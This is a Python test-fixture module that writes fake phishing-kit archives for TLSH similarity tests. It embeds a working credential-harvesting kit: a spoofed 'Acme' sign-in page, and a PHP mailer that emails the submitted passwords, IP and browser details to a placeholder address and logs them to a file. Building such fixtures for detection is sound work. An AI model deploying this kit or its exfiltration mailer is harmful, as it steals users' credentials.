"""Fake phishing-kit archives for TLSH tests.

Placeholder data only (``acme.test``, ``a@x.com``) — see CONTRIBUTING.md.
``build_kit_zip`` writes a small but realistic kit layout (login page,
mailer, CSS, JS, a binary logo) so TLSH has enough varied text to work
with.  Two variants that differ only in the exfil recipient and mail
subject are what an analyst sees when an actor re-sells or re-targets
the same kit.
"""

from __future__ import annotations

import hashlib
import zipfile
from pathlib import Path

INDEX_HTML = """<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Sign in to your Acme account</title>
  <link rel="stylesheet" href="assets/style.css">
  <link rel="icon" href="assets/logo.png">
</head>
<body class="login-body">
  <div class="login-wrapper">
    <div class="login-card">
      <img class="brand-logo" src="assets/logo.png" alt="Acme">
      <h1 class="login-title">Sign in</h1>
      <p class="login-subtitle">Use your Acme work account to continue to the portal.</p>
      <form id="login-form" method="post" action="next.php" autocomplete="off">
        <div class="field">
          <label for="email">Email, phone, or Skype</label>
          <input type="email" id="email" name="email" placeholder="someone@acme.test" required>
        </div>
        <div class="field hidden" id="password-field">
          <label for="password">Password</label>
          <input type="password" id="password" name="password" placeholder="Password">
        </div>
        <div class="error-box" id="error-box" role="alert"></div>
        <div class="actions">
          <a class="link" href="#" id="forgot-link">Forgot my password</a>
          <button type="submit" class="btn-primary" id="next-btn">Next</button>
        </div>
      </form>
      <div class="footer-links">
        <a href="#">Terms of use</a>
        <a href="#">Privacy &amp; cookies</a>
        <span class="dots">...</span>
      </div>
    </div>
  </div>
  <script src="assets/app.js"></script>
</body>
</html>
"""

NEXT_PHP = """<?php
// Result mailer: collects the submitted credentials and forwards them.
error_reporting(0);
session_start();

$recipient = "{recipient}";
$ip = getenv("REMOTE_ADDR");
$useragent = $_SERVER['HTTP_USER_AGENT'];
$hostname = gethostbyaddr($ip);
$date = date("D M d, Y g:i a");

$email = trim($_POST['email']);
$password = trim($_POST['password']);

if (empty($email) || empty($password)) {{
    header("Location: index.html?error=empty");
    exit();
}}

$message  = "--------------+ Acme ReZulT +--------------\\n";
$message .= "Email    : " . $email . "\\n";
$message .= "Password : " . $password . "\\n";
$message .= "--------------+ Client Info +--------------\\n";
$message .= "IP       : " . $ip . "\\n";
$message .= "Hostname : " . $hostname . "\\n";
$message .= "Browser  : " . $useragent . "\\n";
$message .= "Date     : " . $date . "\\n";
$message .= "-------------+ Created by kit author +------------\\n";

$subject = "{subject} | " . $ip;
$headers = "From: Acme Logs <noreply@acme.test>\\r\\n";
$headers .= "MIME-Version: 1.0\\r\\n";
$headers .= "Content-Type: text/plain; charset=UTF-8\\r\\n";

mail($recipient, $subject, $message, $headers);

$fp = fopen("results.txt", "a");
fputs($fp, $message);
fclose($fp);

$_SESSION['attempts'] = isset($_SESSION['attempts']) ? $_SESSION['attempts'] + 1 : 1;
if ($_SESSION['attempts'] < 2) {{
    header("Location: index.html?error=invalid&email=" . urlencode($email));
}} else {{
    header("Location: https://www.acme.test/portal");
}}
exit();
?>
"""

STYLE_CSS = """* { box-sizing: border-box; margin: 0; padding: 0; }
html, body { height: 100%; font-family: "Segoe UI", Helvetica, Arial, sans-serif; }
.login-body { background: #f2f2f2 url("bg.jpg") no-repeat center center fixed;
  background-size: cover; }
.login-wrapper { display: flex; align-items: center; justify-content: center; min-height: 100vh; }
.login-card { width: 440px; max-width: 92vw; padding: 44px; background: #ffffff;
  box-shadow: 0 2px 6px rgba(0, 0, 0, 0.2); }
.brand-logo { height: 24px; margin-bottom: 16px; }
.login-title { font-size: 24px; font-weight: 600; color: #1b1b1b; margin-bottom: 12px; }
.login-subtitle { font-size: 13px; color: #605e5c; margin-bottom: 16px; }
.field { margin-bottom: 16px; }
.field label { display: block; font-size: 13px; color: #323130; margin-bottom: 4px; }
.field input { width: 100%; height: 36px; padding: 6px 10px; border: none;
  border-bottom: 1px solid #666666; font-size: 15px; outline: none; }
.field input:focus { border-bottom-color: #0067b8; }
.hidden { display: none; }
.error-box { color: #e81123; font-size: 13px; min-height: 18px; margin-bottom: 8px; }
.actions { display: flex; align-items: center; justify-content: space-between; margin-top: 24px; }
.link { color: #0067b8; font-size: 13px; text-decoration: none; }
.link:hover { text-decoration: underline; color: #666666; }
.btn-primary { min-width: 108px; height: 32px; border: none; background: #0067b8;
  color: #ffffff; font-size: 15px; cursor: pointer; }
.btn-primary:hover { background: #005da6; }
.footer-links { margin-top: 32px; font-size: 12px; color: #605e5c; }
.footer-links a { color: #605e5c; margin-right: 12px; text-decoration: none; }
@media (max-width: 600px) { .login-card { padding: 24px; box-shadow: none; } }
"""

APP_JS = """(function () {
  'use strict';
  var form = document.getElementById('login-form');
  var emailInput = document.getElementById('email');
  var passwordField = document.getElementById('password-field');
  var passwordInput = document.getElementById('password');
  var errorBox = document.getElementById('error-box');
  var stage = 'email';

  function showError(msg) { errorBox.textContent = msg; }
  function clearError() { errorBox.textContent = ''; }
  function validEmail(value) { return /^[^@\\s]+@[^@\\s]+\\.[^@\\s]+$/.test(value); }

  var params = new URLSearchParams(window.location.search);
  if (params.get('email')) { emailInput.value = params.get('email'); }
  if (params.get('error') === 'invalid') {
    showError('Your account or password is incorrect. Please try again.');
  }

  form.addEventListener('submit', function (evt) {
    clearError();
    if (stage === 'email') {
      evt.preventDefault();
      if (!validEmail(emailInput.value)) {
        showError('Enter a valid email address, phone number, or Skype name.');
        return;
      }
      passwordField.classList.remove('hidden');
      passwordInput.focus();
      stage = 'password';
      return;
    }
    if (!passwordInput.value) {
      evt.preventDefault();
      showError('Please enter your password.');
    }
  });
})();
"""


def fake_logo_png(seed: str = "logo") -> bytes:
    """Deterministic binary blob with a PNG header (contains NUL bytes)."""
    body = b"".join(
        hashlib.sha256(f"{seed}-{i}".encode()).digest() for i in range(128)
    )
    return b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR" + body


def kit_members(
    recipient: str = "a@x.com",
    subject: str = "Acme Login",
    logo_seed: str = "logo",
) -> dict[str, bytes]:
    """Archive member name → bytes for one fake kit variant."""
    return {
        "acme-login/index.html": INDEX_HTML.encode(),
        "acme-login/next.php": NEXT_PHP.format(
            recipient=recipient, subject=subject,
        ).encode(),
        "acme-login/assets/style.css": STYLE_CSS.encode(),
        "acme-login/assets/app.js": APP_JS.encode(),
        "acme-login/assets/logo.png": fake_logo_png(logo_seed),
    }


def single_file_kit_members(
    recipient: str = "a@x.com",
    subject: str = "Acme Login",
) -> dict[str, bytes]:
    """One-file kit: mailer, page, CSS and JS in a single ``index.php``.

    With the edit near the top of the only member, the deflate stream
    diverges for nearly the whole archive — the worst case for
    archive-byte TLSH (distance well above the ``/similar`` default).
    """
    body = (
        NEXT_PHP.format(recipient=recipient, subject=subject)
        + INDEX_HTML
        + "<style>\n" + STYLE_CSS + "</style>\n"
        + "<script>\n" + APP_JS + "</script>\n"
    )
    return {"acme-login/index.php": body.encode()}


def build_kit_zip(
    path: Path,
    members: dict[str, bytes] | None = None,
    order: list[str] | None = None,
) -> Path:
    """Write *members* (default: variant A) to a deflated ZIP at *path*.

    Timestamps are pinned so the archive bytes are reproducible.
    """
    members = members if members is not None else kit_members()
    names = order if order is not None else list(members)
    path.parent.mkdir(parents=True, exist_ok=True)
    with zipfile.ZipFile(path, "w") as zf:
        for name in names:
            info = zipfile.ZipInfo(name, date_time=(2026, 1, 1, 0, 0, 0))
            info.compress_type = zipfile.ZIP_DEFLATED
            zf.writestr(info, members[name])
    return path
